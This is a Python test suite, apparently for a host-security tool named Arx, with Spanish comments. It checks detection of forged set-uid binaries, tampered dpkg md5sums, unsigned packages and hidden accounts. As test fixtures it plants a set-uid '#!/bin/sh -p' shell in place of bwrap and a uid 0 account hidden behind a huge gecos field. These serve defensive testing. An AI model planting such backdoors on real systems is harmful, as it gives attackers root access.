        self.assertEqual(users._listed_as("/usr/lib/x/helper", "x"), ["usr/lib/x/helper", "lib/x/helper"])
        bwrap, info = self.sealed_host({"bubblewrap": True})
        old = bwrap.replace("/usr/bin/", "/bin/")
        with open(os.path.join(info, "bubblewrap.md5sums"), encoding="utf-8") as f:
            line = f.read()
        with open(os.path.join(info, "bubblewrap.md5sums"), "w", encoding="utf-8") as f:
            f.write(line.replace(bwrap.lstrip("/"), old.lstrip("/")))
        with mock.patch.object(pkgdb, "variants", lambda p: list(dict.fromkeys([p, p.replace("/usr/bin/", "/bin/"), p.replace("/usr/bin/", "/bin/").replace("/bin/", "/usr/bin/")]))):
            for pkg in ("bubblewrap", "?"):
                users._claims_memo.clear()
                self.assertIs(users.packaged_setuid(bwrap, pkg), True, pkg)
            users._claims_memo.clear()
            both = users._claims_for([bwrap, old])                      # las dos formas a la vez: cada una con lo suyo
            self.assertEqual([len(both[p]) for p in (bwrap, old)], [1, 1])
            with open(bwrap, "w") as f:
                f.write("una copia de bash")
            for pkg in ("bubblewrap", "?"):
                users._claims_memo.clear()
                self.assertIs(users.packaged_setuid(bwrap, pkg), False, pkg)

    def test_while_the_whole_seal_is_made_again_it_is_a_note_not_a_critical(self):
        """El sello no era el del registro: todo se vuelve a comprobar contra la firma y ya lo dice un crítico propio. Lo
        que aún no se comprobó no es «otro fichero» si es el que dice su .md5sums; lo que no lo es, sí."""
        bwrap, _info = self.sealed_host({"bubblewrap": None})
        self.origin = {"bubblewrap": None}
        rec = self.store["pkgs"]["bubblewrap:arm64"]
        rec["lvl"] = "pending"
        with mock.patch.object(users, "_real_transaction", lambda st, md5file: None):
            self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), False)       # un cambio de versión sin explicar
            self.store["tampered"] = {"at": 1}
            self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))
            self.assertEqual(users.UNCHECKED_WHY[bwrap], "unverified")
            rec["prev"] = "0.10.0-1"                                               # y con uno sí: como siempre
            self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), False)
            rec.pop("prev")
            with open(bwrap, "w") as f:
                f.write("una copia de bash")
            self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), False)

    def test_a_seal_that_is_not_the_one_in_the_log_says_nothing_of_a_package(self):
        from arx.modules import pkgseal
        bwrap, _info = self.sealed_host({"bubblewrap": True})
        other = "AB" * 20
        self.store["anchors"] = {other: {"how": "package:debian-archive-keyring"}}
        self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), True)
        self.assertTrue(users._official_fpr(other, self.store, "debian"))
        for says in (True, False, None):                                       # diga lo que diga el sello
            with self.subTest(says=says), mock.patch.object(pkgseal, "bound", lambda store=None: "tampered"), \
                    mock.patch.object(pkgseal, "manifest_ok", lambda pkg, path=None, says=says: says):
                self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))
                self.assertEqual(users.UNCHECKED_WHY[bwrap], "unverified")
                self.assertFalse(users._official_fpr(other, self.store, "debian"))
                self.assertTrue(users._official_fpr(DEB, self.store, "debian"))
        with open(bwrap, "w") as f:
            f.write("una copia de bash")
        with mock.patch.object(pkgseal, "bound", lambda store=None: "tampered"):
            self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), False)   # y otro fichero sigue siendo otro

    def test_without_a_sealed_record_it_is_a_note_not_a_critical(self):
        bwrap, _info = self.sealed_host({})                                   # pkgseal aún no juzgó bubblewrap
        self.assertIsNone(users.packaged_setuid(bwrap, "?"))
        suid = [("/usr/bin/bwrap", os.lstat(bwrap), "?")]
        ctx = self.ctx(suid=suid, escapes=lambda path: True, packaged_setuid=lambda path, pkg: None)
        inv = {a["name"]: a for a in users.inventory(ctx, note=False)}
        self.assertNotIn("suid_escape", [p["code"] for a in inv.values() for p in a["paths"]])
        self.assertEqual(inv["bob"]["level"], 2)
        self.assertTrue(any("/usr/bin/bwrap" in n for n in ctx["notes"]), ctx["notes"])

    def test_the_package_fingerprint_decides_the_exemption(self):
        """Con dpkg: un nombre de los hechos para ser set-uid, en la ruta que lista su paquete, y su .md5sums cuadra."""
        import hashlib
        from arx.modules import aptchain, pkgdb
        info = os.path.join(self.d, "dpkg-info")
        os.makedirs(info)
        bwrap = self.write("usr/bin/bwrap", "bubblewrap de verdad", 0o4755)
        rel = bwrap.lstrip("/")
        good = hashlib.md5(b"bubblewrap de verdad").hexdigest()
        with open(os.path.join(info, "bubblewrap.md5sums"), "w") as f:
            f.write(f"{good}  {rel}\n")
        from arx.modules import pkgseal
        status = {"name": "bubblewrap", "arch": "amd64", "version": "1", "conffiles": {}}
        with mock.patch.object(aptchain, "DPKG_INFO", info), mock.patch.object(pkgdb, "backend", lambda: "dpkg"), \
                mock.patch.object(pkgseal, "manifest_ok", lambda pkg, path=None: True), \
                mock.patch.object(pkgseal, "origin", lambda pkg: "signed"), \
                mock.patch.object(pkgseal, "_status_for", lambda pkg: dict(status) if pkg.startswith("bubblewrap")
                                  or pkg == "mine" else None), \
                mock.patch.object(pkgseal, "load", lambda: {"pkgs": {
                    "bubblewrap": {"ver": "1", "signer": DEB}, "bubblewrap:amd64": {"ver": "1", "signer": DEB},
                    "mine": {"ver": "1", "signer": DEB}}}):
            self.assertTrue(users.packaged_setuid(bwrap, "bubblewrap"))
            self.assertTrue(users.packaged_setuid(bwrap, "bubblewrap:amd64"))
            users._claims_memo.clear()
            self.assertTrue(users.packaged_setuid(bwrap, "?"))                     # dpkg no contestó: lo sellado decide
            self.assertFalse(users.packaged_setuid(bwrap, None))
            self.assertFalse(users.packaged_setuid(bwrap, "otro"))                 # no es la ruta de ese paquete
            with open(bwrap, "w") as f:
                f.write("una copia de bash")                                       # el mismo nombre, otra cosa
            self.assertFalse(users.packaged_setuid(bwrap, "bubblewrap"))
            copy = self.write("usr/bin/mysetuid", "x", 0o4755)                     # no está hecho para ser set-uid
            with open(os.path.join(info, "mine.md5sums"), "w") as f:
                f.write(f"{hashlib.md5(b'x').hexdigest()}  {copy.lstrip('/')}\n")
            self.assertFalse(users.packaged_setuid(copy, "mine"))

    def test_the_redaction_mark_does_not_depend_on_the_language(self):
        out = "User x may run the following commands on h:\n    (root) /usr/bin/mysql -pSuperSecreto1 db\n"
        self.assertEqual(users.sudo_grants(out)[0]["cmd"], "/usr/bin/mysql -p**** db")

    def test_an_empty_password_without_permit_empty_passwords_is_not_a_password_login(self):
        self.write("etc/sudoers.d/96-np", "nopass ALL=(ALL) ALL\n")
        SUDO["nopass"] = "User nopass may run the following commands on host:\n    (ALL : ALL) ALL\n"
        self.addCleanup(SUDO.pop, "nopass", None)
        codes = [s["code"] for s in self.inv()["nopass"]["signals"]]
        self.assertNotIn("password_no_2fa", codes)
        self.write("etc/ssh/sshd_config", "PasswordAuthentication yes\nPermitEmptyPasswords yes\n")
        self.assertIn("password_no_2fa", [s["code"] for s in self.inv()["nopass"]["signals"]])


class Rev013f1e(Tree):
    """rev-013-f1e: W1 (con root no se provoca «sin comprobar») y W2 (una cuenta escondida en una línea enorme)."""

    origin: dict = {}
    extra_status: dict = {}
    sealed_host = Minor.sealed_host

    def test_w1a_a_md5sums_of_an_invented_package_is_nobody(self):
        import hashlib
        _bwrap, info = self.sealed_host({"bubblewrap": True})
        fake = self.write("usr/local/bin/bwrap", "#!/bin/sh -p", 0o4755)
        with open(os.path.join(info, "inventado.md5sums"), "w") as f:
            f.write(f"{hashlib.md5(b'#!/bin/sh -p').hexdigest()}  {fake.lstrip('/')}\n")
        users._claims_memo.clear()
        self.assertIs(users.packaged_setuid(fake, "?"), False)              # ni en el status ni en el registro: escape
        self.assertIs(users.packaged_setuid(fake, "inventado"), False)
        self.assertIs(users.verify_claim_now(fake, "inventado"), False)     # ni el informe lo deja «sin comprobar»

    def test_w1b_a_version_raised_by_hand_without_a_transaction_is_tampering(self):
        import hashlib
        _bwrap, info = self.sealed_host({"bubblewrap": None})               # manifest_ok: «no sé» (otra versión)
        fake = self.write("usr/local/bin/bwrap", "#!/bin/sh -p", 0o4755)
        with open(os.path.join(info, "bubblewrap.md5sums"), "a") as f:
            f.write(f"{hashlib.md5(b'#!/bin/sh -p').hexdigest()}  {fake.lstrip('/')}\n")
        self.status["version"] = "9.9"                                      # subida a mano en el status
        with mock.patch.object(users, "_package_manager_writing", lambda name, proc="/proc": False):
            self.assertIs(users.packaged_setuid(fake, "bubblewrap"), False)
        users._tx_memo.clear()
        writing = mock.patch.object(users, "_package_manager_writing", lambda name, proc="/proc": name == "bubblewrap")
        # U1: un apt o un dpkg de verdad parados (en la pregunta, en un FIFO): el paquete sigue «installed» en el status
        self.status["state"] = "installed"
        with writing:
            self.assertIs(users.packaged_setuid(fake, "bubblewrap"), False)
        # V1: el paquete a medias, un gestor de paquetes escribiendo JUSTO ese paquete, y el fichero es el de su línea:
        # sin comprobar
        self.status["state"] = "unpacked"
        root = mock.patch.object(users, "_is_root", lambda: True)   # lo que Arx recuerda, solo como root
        root.start()
        self.addCleanup(root.stop)
        with writing:
            self.assertIsNone(users.packaged_setuid(fake, "bubblewrap"))
            self.assertEqual(users.UNCHECKED_WHY[fake], "transaction")
        with mock.patch.object(users, "_package_manager_writing", lambda name, proc="/proc": name == "otro"):
            self.assertIs(users.packaged_setuid(fake, "bubblewrap"), False)   # escribe otro paquete: no vale
        # U1: Arx vio esa versión a medias hace más de TX_MAX_S (aunque el gestor se vuelva a lanzar): escape
        tx = users.config.read_json(users.config.state_dir() / "users-tx.json", {})
        self.assertEqual(len(tx), 1)
        users.config.write_json(users.config.state_dir() / "users-tx.json", {k: users.obstime.stamp(-5) for k in tx})
        with writing:
            self.assertIs(users.packaged_setuid(fake, "bubblewrap"), False)

    def test_u2_the_seal_exempts_only_what_the_distribution_signed(self):
        """U2 con el sello: el registro de pkgseal dice con qué llave se verificó el paquete; solo eximen las de los
        archivos de la distribución (o una que trajo después su paquete de llaves, ya verificado)."""
        bwrap, _info = self.sealed_host({"bubblewrap": True})
        rec = self.store["pkgs"]["bubblewrap:arm64"]
        self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), True)          # Debian: exento
        rec["signer"] = "D" * 40                                                 # un tercero fijado al primer uso
        self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))
        self.assertEqual(users.UNCHECKED_WHY[bwrap], "thirdparty")
        self.assertIn("lo firma un repositorio de terceros", users.unchecked_text("thirdparty", "/x"))
        self.store["anchors"] = {"D" * 40: {"how": "package:debian-archive-keyring"}}   # la rotación de Debian
        self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), True)
        rec.pop("signer")                                                        # sellado antes de apuntarlo
        self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))
        self.assertEqual(users.UNCHECKED_WHY[bwrap], "unverified")
        rec["signer"] = "launchpad"                                              # Launchpad solo vale en Ubuntu
        self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))
        with mock.patch.object(archivekeys, "host_distro", lambda root="": "ubuntu"):
            self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), True)
        with open(bwrap, "w") as f:                                              # y otro fichero: escape, como siempre
            f.write("#!/bin/sh -p")
        rec["signer"] = "D" * 40
        self.store.pop("anchors")
        self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), False)

    def test_u2_the_package_list_of_official_keys(self):
        self.assertEqual(archivekeys.label(DEB), "Debian Archive Automatic Signing Key (13/trixie)")
        for distro in ("debian", "ubuntu", "rhel", "rocky", "almalinux", "fedora", "amzn"):
            self.assertTrue(archivekeys.OFFICIAL[distro], distro)
            for fpr in archivekeys.OFFICIAL[distro]:
                self.assertRegex(fpr, r"^([0-9A-F]{40}|[0-9A-F]{64})$")
        osr = self.write("etc/os-release", 'NAME="Rocky Linux"\nID="rocky"\nID_LIKE="rhel centos fedora"\n')
        with mock.patch.object(archivekeys, "host_distro", self.real_distro):   # la de verdad, sobre el árbol
            self.assertEqual(archivekeys.host_distro(self.root), "rocky")
            with open(osr, "w") as f:
                f.write("ID=linuxmint\nID_LIKE=ubuntu\n")
            self.assertIsNone(archivekeys.host_distro(self.root))             # no reconocida: sin comprobar

    def test_a_raised_version_that_the_seal_marked_local_is_still_tampering(self):
        """Lab de U1: tras una versión subida a mano, la pasada de pkgseal la deja «local» (ningún índice firmado la
        sirve) con la de antes apuntada; eso no la blanquea: sin transacción de verdad, escape. Lo instalado antes de
        Arx en una versión retirada (local, sin otra antes), sin comprobar con su texto."""
        import hashlib
        _bwrap, info = self.sealed_host({"bubblewrap": None})
        fake = self.write("usr/local/bin/bwrap", "#!/bin/sh -p", 0o4755)
        sums = os.path.join(info, "bubblewrap.md5sums")
        with open(sums, "a") as f:
            f.write(f"{hashlib.md5(b'#!/bin/sh -p').hexdigest()}  {fake.lstrip('/')}\n")
        from arx.modules import pkgseal
        with open(sums, "rb") as fh:
            md5 = pkgseal._digest(fh.read())
        self.status["version"] = "9.9"
        self.store["pkgs"]["bubblewrap:arm64"] = {"ver": "9.9", "md5": md5, "lvl": "local", "prev": "0.11.0-2",
                                                  "prev_lvl": "signed"}
        self.origin = {"bubblewrap": "local"}
        with mock.patch.object(users, "_package_manager_writing", lambda name, proc="/proc": False):
            self.assertIs(users.packaged_setuid(fake, "bubblewrap"), False)
            self.store["pkgs"]["bubblewrap:arm64"].pop("prev")
            users.UNCHECKED_WHY.clear()
            self.assertIsNone(users.packaged_setuid(fake, "bubblewrap"))
            self.assertEqual(users.UNCHECKED_WHY[fake], "retired")

    def test_u1_the_dpkg_lock_held_by_the_manager_and_for_less_than_the_limit(self):
        """U1: el cerrojo de dpkg (/proc/locks, por su inodo) lo tiene el gestor o quien lo lanzó (apt sobre dpkg), y
        ese proceso arrancó hace menos de TX_MAX_S. Un /proc de mentira."""
        from arx.modules import kguard
        proc = os.path.join(self.d, "proc")
        lock = self.write("var/lib/dpkg/lock-frontend", "")
        ino = os.stat(lock).st_ino
        clk = os.sysconf("SC_CLK_TCK")

        def task(pid, ppid, started_s, argv):
            os.makedirs(os.path.join(proc, str(pid), "fd"), exist_ok=True)
            fields = ["S", str(ppid)] + ["0"] * 17 + [str(int(started_s * clk))]
            with open(os.path.join(proc, str(pid), "stat"), "w") as f:
                f.write(f"{pid} (x) " + " ".join(fields) + " 0 0\n")
            with open(os.path.join(proc, str(pid), "cmdline"), "w") as f:
                f.write("\0".join(argv) + "\0")
        os.makedirs(proc, exist_ok=True)
        with open(os.path.join(proc, "uptime"), "w") as f:
            f.write("10000.00 1.00\n")
        task(500, 1, 9900, ["apt-get", "install", "--reinstall", "bubblewrap"])   # apt: tiene el cerrojo
        task(501, 500, 9950, ["dpkg", "--unpack", "/var/cache/apt/archives/bubblewrap_0.11_arm64.deb"])
        locks = os.path.join(proc, "locks")

        def holders(text):
            with open(locks, "w") as f:
                f.write(text)
            users._tx_memo.clear()
        self.addCleanup(users._tx_memo.clear)
        with mock.patch.object(users, "DPKG_LOCK", lock), \
                mock.patch.object(kguard, "package_transaction", lambda pid, proc="/proc", depth=1: True):
            holders(f"1: POSIX  ADVISORY  WRITE 500 fd:01:{ino} 0 EOF\n")
            self.assertEqual(users._lock_holders(proc, lock), {500})
            self.assertEqual(users._holder_of(501, {500}, proc), 500)
            self.assertAlmostEqual(users._proc_age(500, proc), 100, delta=1)
            self.assertTrue(users._package_manager_writing("bubblewrap", proc))
            holders(f"1: POSIX  ADVISORY  WRITE 777 fd:01:{ino} 0 EOF\n1: -> POSIX  ADVISORY  WRITE 500 fd:01:{ino} 0 "
                    "EOF\n")   # lo tiene otro; apt solo espera
            self.assertFalse(users._package_manager_writing("bubblewrap", proc))
            holders("")   # nadie tiene el cerrojo
            self.assertFalse(users._package_manager_writing("bubblewrap", proc))
            holders(f"1: POSIX  ADVISORY  WRITE 500 fd:01:{ino} 0 EOF\n")
            task(500, 1, 10000 - users.TX_MAX_S - 60, ["apt-get", "install", "--reinstall", "bubblewrap"])
            users._tx_memo.clear()
            self.assertFalse(users._package_manager_writing("bubblewrap", proc))   # más de TX_MAX_S con el cerrojo

            def dpkg(argv, opened=None):
                """Un dpkg con el cerrojo, lanzado desde una carpeta que tiene los .deb."""
                task(502, 1, 9950, argv)
                for n, to in (("cwd", debs), ("fd/7", opened)):
                    at = os.path.join(proc, "502", n)
                    if os.path.lexists(at):
                        os.unlink(at)
                    if to:
                        os.symlink(to, at)
                users._tx_memo.clear()
                return [n for n in ("bubblewrap", "sudo") if users._package_manager_writing(n, proc)]
            debs = os.path.join(self.d, "debs")
            inside = {os.path.join(debs, "paquete"): "bubblewrap", os.path.join(debs, "sudo_1_arm64.deb"): "bubblewrap"}
            holders(f"1: POSIX  ADVISORY  WRITE 502 fd:01:{ino} 0 EOF\n")
            with mock.patch.object(selfprotect, "package_name", lambda p: inside.get(os.path.normpath(p))):   # lo que dice dentro manda sobre el nombre
                self.assertEqual(dpkg(["dpkg", "-i", "paquete"]), ["bubblewrap"])
                self.assertEqual(dpkg(["dpkg", "-i", "./sudo_1_arm64.deb"]), ["bubblewrap"])
                self.assertEqual(dpkg(["dpkg", "-i", "x"], opened=os.path.join(debs, "paquete")), ["bubblewrap"])
                self.assertEqual(dpkg(["dpkg", "-i", "sudo_2_arm64.deb"]), ["sudo"])   # ya no está: por su nombre
                self.assertEqual(dpkg(["dpkg", "-i", "x"], opened=f"{debs}/sudo_2_arm64.deb"), ["sudo"])
                self.assertEqual(dpkg(["dpkg", "-i", "x"]), [])

    def test_v1_a_replaced_helper_in_a_first_use_seal_is_forged_not_unchecked(self):
        """rev-013-f1f, V1: /usr/bin/bwrap sustituido por sh -p en un paquete sellado al primer uso y sin verificar:
        la huella no es la de su línea del .md5sums → escape (suid_forged), no «sin comprobar»."""
        bwrap, _info = self.sealed_host({"bubblewrap": True})
        self.store["pkgs"]["bubblewrap:arm64"]["lvl"] = "tofu"
        self.origin = {"bubblewrap": None}
        self.assertIsNone(users.packaged_setuid(bwrap, "bubblewrap"))        # el de verdad: sin comprobar
        with open(bwrap, "w") as f:
            f.write("#!/bin/sh -p")
        self.assertIs(users.packaged_setuid(bwrap, "bubblewrap"), False)     # sustituido: escape
        suid = [("/usr/bin/bwrap", os.lstat(bwrap), "bubblewrap")]
        real = lambda path, pkg: users.packaged_setuid(self.root + path, pkg)   # noqa: E731
        bob = self.inv(suid=suid, escapes=lambda path: False, packaged_setuid=real)["bob"]
        self.assertIn("suid_forged", [p["code"] for p in bob["paths"]])

    def test_w1_each_reason_has_its_own_text(self):
        texts = {w: users.unchecked_text(w, "/x") for w in ("nodpkg", "transaction", "unverified", "unsealed", "offline")}
        self.assertEqual(len(set(texts.values())), 5)
        self.assertIn("no contestó", texts["nodpkg"])
        self.assertNotIn("no contestó", texts["transaction"])

    def test_w2_an_account_hidden_in_a_huge_gecos_is_seen_with_its_signal(self):
        gecos = "g" * (17 << 20)
        with open(os.path.join(self.root, "etc/passwd"), "a") as f:
            f.write(f"oculta:x:0:0:{gecos}:/root:/bin/bash\n")
        with open(os.path.join(self.root, "etc/group"), "a") as f:     # y miembro de docker al final de otra enorme
            f.write("docker2:x:998:" + ",".join(f"n{i}" for i in range(2_000_000)) + ",oculta\n")
        accs = {a["name"]: a for a in users.read_passwd(self.root)}
        self.assertIn("oculta", accs)
        self.assertEqual((accs["oculta"]["uid"], accs["oculta"]["shell"]), (0, "/bin/bash"))
        groups = users.read_groups(self.root, {"oculta", "bob"})
        self.assertIn("oculta", groups["docker2"][1])
        inv = self.inv()
        self.assertIn("long_line", [g["code"] for g in inv["oculta"]["signals"]])
        self.assertIn("uid0_other", [g["code"] for g in inv["oculta"]["signals"]])

    def test_w2_a_huge_sudoers_line_asks_every_account(self):
        with open(os.path.join(self.root, "etc/sudoers.d/97-big"), "w") as f:
            f.write("User_Alias BIG = " + ", ".join(f"u{i}" for i in range(2_000_000)) + ", oculta\nBIG ALL=(ALL) ALL\n")
        self.assertTrue(users.sudo_scope(self.root)["unknown"])


class InstalledSetuid(Tree):
    """Un set-uid que acaba de dejar el gestor de paquetes (exim4, bwrap) no cuenta para el nivel de las cuentas hasta
    saber si su paquete está firmado, con un tope; sin firma, sin cuadrar o de ningún paquete, avisa enseguida."""

    origin: dict = {}
    extra_status: dict = {}
    sealed_host = Minor.sealed_host
    run_guard = GuardAlert.run_guard

    def setUp(self):
        import time
        from arx.modules import pkgtx
        from arx.modules.response import policy
        super().setUp()
        self.root = os.path.realpath(self.root)
        for memo, fresh in ((users._acct, users._ACCT0), (pkgtx._windows_cache, {"sig": None, "windows": {}}),
                            (pkgtx._running, {"at": float("-inf"), "yes": False})):
            memo.clear()
            memo.update(fresh)
            self.addCleanup(lambda m=memo, f=fresh: (m.clear(), m.update(f)))
        self.sealed = {"bubblewrap": None}
        self.bwrap, self.info = self.sealed_host(self.sealed)
        self.rec = self.store["pkgs"].pop("bubblewrap:arm64")
        self.store["pkgs"]["coreutils:arm64"] = {"ver": "9", "lvl": "signed", "first": True}
        self.suid = []
        self.calls, self.window = 0, None
        self.log = self.write("var/log/dpkg.log", "")
        real = time.time
        self.later = 0
        for obj, name, value in ((pkgtx, "_logs", lambda: (self.log,)), (time, "time", lambda: real() + self.later),
                                 (policy, "_package_manager_running", lambda *a, **k: False)):
            p = mock.patch.object(obj, name, value)
            p.start()
            self.addCleanup(p.stop)
        self.listed = True   # lo sirve un repositorio firmado
        p = mock.patch.object(users, "_in_lists", lambda st: self.listed)
        p.start()
        self.addCleanup(p.stop)
        self.run_guard("a")   # las cuentas, conocidas de antes
        self.at = NOW

    def test_what_no_signed_repository_serves_is_said_at_once(self):
        self.install()
        self.later = 5
        for listed in (True, None):                          # lo sirve, o no se puede decir: se espera
            self.listed = listed
            self.assertIsNone(users.packaged_setuid(self.bwrap, "bubblewrap"))
        self.listed = False
        self.assertIs(users.packaged_setuid(self.bwrap, "bubblewrap"), False)
        self.assertTrue(any(sev == "crit" for sev, _a, _b in self.levels("b")))

    def fresh(self, owners=None):
        """Con el último recálculo hecho y sin que cambie nada de lo que mira la firma de las cuentas."""
        from arx.modules import pkgdb, pkgstory
        self.runs = []
        for obj, name, value in ((pkgstory, "installs", lambda now: self.runs),
                                 (users, "_files_put", lambda name: [self.bwrap, "/etc/passwd"]),
                                 (pkgdb, "owners", owners or (lambda paths: {}))):
            p = mock.patch.object(obj, name, value)
            p.start()
            self.addCleanup(p.stop)
        self.addCleanup(users._asked_setuid.clear)
        self.owned = mock.patch.object(users, "_lstat", lambda p: os.stat_result((*os.lstat(p)[:4], 0, 0, *os.lstat(p)[6:]))
                                       if os.path.lexists(p) else None)
        self.owned.start()
        self.addCleanup(self.owned.stop)
        users._acct["suid"] = []

    def test_a_new_setuid_is_looked_at_in_the_next_sweep(self):
        self.fresh()
        x = self.write("usr/local/bin/x", "x", 0o4755)
        self.write("usr/local/bin/y", "y", 0o755)
        self.run_guard("a", self.at + 1)
        calls = self.calls
        self.run_guard("a", self.at + 5)
        self.assertEqual(self.calls, calls)                  # sin pedirlo, nada que rehacer
        self.suid = [(x, None)]
        users.ask_setuid([x, None])
        self.assertTrue(any(f["sev"] == "crit" for f in self.run_guard("a", self.at + 10)))
        self.assertIn((x, None), users._acct["suid"])
        calls = self.calls
        users.ask_setuid([x])                                # ya lo conoce
        users.ask_setuid([os.path.join(os.path.dirname(x), "y"), "/no/existe"])
        self.run_guard("a", self.at + 15)
        self.assertEqual(self.calls, calls)

    def test_a_closed_install_is_looked_at_once(self):
        self.fresh()
        calls = self.calls
        self.runs = [{"key": "1", "t0": 1, "t1": None, "packages": {"bubblewrap": "1"}}]
        self.run_guard("a", self.at + 5)
        self.assertEqual(self.calls, calls)                  # aún abierta
        self.runs[0]["t1"] = 9
        self.run_guard("a", self.at + 10)
        self.assertEqual(self.calls, calls + 1)
        users._acct["suid"] = []
        self.run_guard("a", self.at + 15)
        self.assertEqual(self.calls, calls + 1)

    def factory(self):
        self.calls += 1
        return self.ctx(known=users.load_known(), escapes=lambda path: True, packaged_setuid=users.packaged_setuid,
                        suid=[(p, os.lstat(p), pkg) for p, pkg in self.suid])

    def install(self, ver="0.11.0-2"):
        import time
        at = lambda s: time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(time.time() + s))   # noqa: E731
        self.write("var/log/dpkg.log", f"{at(-3)} startup archives unpack\n{at(-3)} install bubblewrap:arm64 <none> {ver}\n"
                                       f"{at(1)} status unpacked bubblewrap:arm64 {ver}\n"
                                       f"{at(1)} configure bubblewrap:arm64 {ver} <none>\n"
                                       f"{at(2)} status installed bubblewrap:arm64 {ver}\n")
        self.suid = [(self.bwrap, "bubblewrap")]

    def levels(self, sig):
        self.at += 60
        return [(f["sev"], f["target"]["previous"], f["target"]["level"]) for f in self.run_guard(sig, self.at)
                if f["kind"] == "account_level_changed"]

    def seal(self, lvl, ok, **more):
        self.sealed["bubblewrap"] = ok
        self.store["pkgs"]["bubblewrap:arm64"] = {**self.rec, "lvl": lvl, **more}

    def test_a_signed_package_says_nothing_going_up_nor_down(self):
        self.install()
        self.assertEqual(self.levels("b"), [])
        self.assertEqual(users.UNCHECKED_WHY[self.bwrap], "transaction")
        self.seal("pending", None, txn=True)
        self.assertEqual(self.levels("c"), [])
        self.seal("signed", True)
        self.assertEqual(self.levels("d"), [])
        self.assertIs(users.packaged_setuid(self.bwrap, "bubblewrap"), True)
        self.suid = []                                       # y al quitarlo, tampoco
        self.assertEqual(self.levels("e"), [])

    def test_it_is_looked_at_again_on_its_own_while_it_waits(self):
        self.install()
        self.assertEqual(self.levels("b"), [])
        self.seal("local", None)
        calls = self.calls
        self.assertEqual(self.run_guard("b", self.at + 5), [])
        self.assertEqual(self.calls, calls)
        self.assertIn(("crit", 4), {(f["sev"], f["target"]["level"]) for f in self.run_guard("b", self.at + 90)})
        self.assertFalse(users._acct["settling"])

    def test_after_the_deadline_it_is_said(self):
        for state in ({}, {"lvl": "pending", "ok": None}, {"lvl": "pending", "ok": False, "bad": {"kind": "unverified"}}):
            with self.subTest(state):
                self.later = 0
                self.install()
                if state:
                    self.seal(**state)
                self.assertIsNone(users.packaged_setuid(self.bwrap, "bubblewrap"))
                self.later = users.SETTLE_MAX_S + 30
                self.assertIs(users.packaged_setuid(self.bwrap, "bubblewrap"), False)
        self.assertTrue(any(sev == "crit" for sev, _a, _b in self.levels("b")))
        self.seal("signed", True)                            # se dijo al subir: también al bajar
        self.assertEqual({sev for sev, _a, _b in self.levels("c")}, {"info"})

    def test_an_unsigned_package_is_said(self):
        self.install()
        self.seal("local", None)
        self.assertTrue(any(sev == "crit" for sev, _a, _b in self.levels("b")))
        self.assertEqual(self.levels("c"), [])               # y no se desdice sola
        self.store["pkgs"]["bubblewrap:arm64"]["first"] = True   # ya estaba cuando se instaló Arx: anotado, como siempre
        self.assertIsNone(users.packaged_setuid(self.bwrap, "bubblewrap"))

    def test_a_package_that_does_not_match_is_said(self):
        self.install()
        self.seal("mismatch", False, bad={"kind": "mismatch"})
        self.assertTrue(any(sev == "crit" for sev, _a, _b in self.levels("b")))

    def test_a_file_that_is_not_the_one_of_the_package_is_said(self):
        self.install()
        self.write("usr/bin/bwrap", "otra cosa", 0o4755)
        self.assertTrue(any(sev == "crit" for sev, _a, _b in self.levels("b")))

    def test_without_a_package_action_that_put_it_it_is_said(self):
        self.install(ver="0.9")                              # el registro habla de otra versión
        self.assertIs(users.packaged_setuid(self.bwrap, "bubblewrap"), False)
        self.write("var/log/dpkg.log", "")
        self.assertIs(users.packaged_setuid(self.bwrap, "bubblewrap"), False)

    def test_a_file_being_put_in_place_waits_for_its_name(self):
        from arx.modules.response import policy
        half = self.write("usr/bin/bwrap.dpkg-new", "x", 0o4755)
        self.assertFalse(users._half_placed(half))           # sin instalación en marcha
        self.install()
        with mock.patch.object(policy, "_package_manager_running", lambda *a, **k: True):
            self.assertTrue(users._half_placed(half))
            self.assertFalse(users._half_placed(self.write("usr/local/bin/x", "x", 0o4755)))
        self.later = 120
        self.assertFalse(users._half_placed(half))           # se quedó ahí

    def test_a_setuid_of_no_package_is_said(self):
        self.install()
        self.suid = [(self.write("usr/local/bin/x", "x", 0o4755), None)]
        self.assertTrue(any(sev == "crit" for sev, _a, _b in self.levels("b")))


class InLists(unittest.TestCase):
    """Si las listas firmadas del disco sirven justo ese paquete, versión y resumen."""

    ST = {"name": "bubblewrap", "arch": "arm64", "version": "0.11.0-2"}

    def ask(self, records=None, debs=(), certs=(1,), releases=("r",), unsupported=(), unverified=None, seen=None):
        from arx.modules import aptchain, pkgseal
        key = ("bubblewrap", "arm64", "0.11.0-2")

        def signed(certs, wanted, unsupported=None):
            if unsupp and unsupported is not None:
                unsupported["r"] = {"pkgs": [list(key)]}
            return {key: records} if records else {}
        unsupp = unsupported
        users._listed.clear()
        self.addCleanup(users._listed.clear)
        with mock.patch.multiple(aptchain, release_files=lambda: list(releases), signed_records=signed,
                                 local_debs=lambda *a: list(debs), load_release=lambda p, c: None,
                                 _release_signatures=lambda p: b"s" if unverified else b"",
                                 unverified_release=lambda p: "raw", index_files=lambda raw: [("f", "rel")],
                                 deb_records=lambda f, want, *a: {key: [{}]} if unverified == "trae" else {}), \
                mock.patch.multiple(pkgseal, load=lambda: {}, anchor_certs=lambda s: list(certs), _lists_sig=lambda: "l",
                                    _sha256_of=lambda p: p,
                                    _record_for=lambda s, n: {"seen": {"ver": seen}} if seen else None):
            return users._in_lists(self.ST)

    def test_served(self):
        self.assertIs(self.ask([{"sha256": "aa"}]), True)
        self.assertIs(self.ask([{"sha256": "aa"}], debs=["aa"]), True)
        self.assertIs(self.ask(seen="0.11.0-2"), True)

    def test_not_served(self):
        self.assertIs(self.ask(), False)
        self.assertIs(self.ask([{"sha256": "aa"}], debs=["bb"]), False)   # otro .deb con el mismo nombre y versión
        self.assertIs(self.ask(seen="0.10"), False)
